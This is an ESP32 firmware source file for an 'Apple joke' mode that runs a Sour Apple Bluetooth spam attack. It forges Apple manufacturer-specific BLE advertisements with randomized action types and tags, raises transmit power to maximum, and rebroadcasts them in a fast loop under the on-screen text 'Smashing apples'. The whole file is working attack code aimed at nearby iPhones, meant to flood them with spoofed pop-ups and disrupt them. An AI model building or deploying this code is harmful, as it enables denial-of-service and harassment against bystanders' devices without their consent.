#include "defines.h"

#if APPLE_JOKE
#include "appleJoke.h"
#include "appleSour.h"
#include <BLEDevice.h>
#include <BLEUtils.h>
#include <BLEServer.h>
#include "esp_bt.h"

BLEAdvertising *SourPAdvertising;
BLEServer *SourPServer;
static unsigned long s_sourStartMs = 0;

// https://github.com/RapierXbox/ESP32-Sour-Apple

BLEAdvertisementData getOAdvertisementData() {
  BLEAdvertisementData randomAdvertisementData = BLEAdvertisementData();
  uint8_t packet[17];
  uint8_t i = 0;

  packet[i++] = 16;    // Packet Length
  packet[i++] = 0xFF;        // Packet Type (Manufacturer Specific)
  packet[i++] = 0x4C;        // Packet Company ID (Apple, Inc.)
  packet[i++] = 0x00;        // ...
  packet[i++] = 0x0F;  // Type
  packet[i++] = 0x05;                        // Length
  packet[i++] = 0xC1;                        // Action Flags
  const uint8_t types[] = { 0x27, 0x09, 0x02, 0x1e, 0x2b, 0x2d, 0x2f, 0x01, 0x06, 0x20, 0xc0 };
  packet[i++] = types[rand() % sizeof(types)];  // Action Type
  esp_fill_random(&packet[i], 3); // Authentication Tag
  i += 3;   
  packet[i++] = 0x00;  // ???
  packet[i++] = 0x00;  // ???
  packet[i++] =  0x10;  // Type ???
  esp_fill_random(&packet[i], 3);

  randomAdvertisementData.addData((char *)packet, 17);
  return randomAdvertisementData;
}

void initAppleSour() {
    appleJokeRunning = true;
    s_sourStartMs = millis();
    debugLog("Executing initAppleSour");
    // Show text
    dis->fillScreen(SCWhite);
    simpleCenterText("Smashing apples");
    disUp(true);

    BLEDevice::init("");

    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, ESP_PWR_LVL_P9);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_SCAN ,ESP_PWR_LVL_P9);

    SourPServer = BLEDevice::createServer();

    SourPAdvertising = SourPServer->getAdvertising();
}

void loopAppleSour() {
  debugLog("Executing loopAppleSour");
  if (APPLE_JOKE_TIMEOUT_MS > 0 && (millis() - s_sourStartMs >= APPLE_JOKE_TIMEOUT_MS)) {
      debugLog("Apple sour auto-stop timeout reached");
      switchBack();
      return;
  }
  resetSleepDelay();
  delay(40);
  BLEAdvertisementData advertisementData = getOAdvertisementData();
  SourPAdvertising->setAdvertisementData(advertisementData);
  SourPAdvertising->start();
  delay(20);
  SourPAdvertising->stop();

  useButton();
}

void exitAppleSour() {
    debugLog("Executing exitAppleSour");
    BLEDevice::deinit(true);
    appleJokeRunning = false;
}

#endif
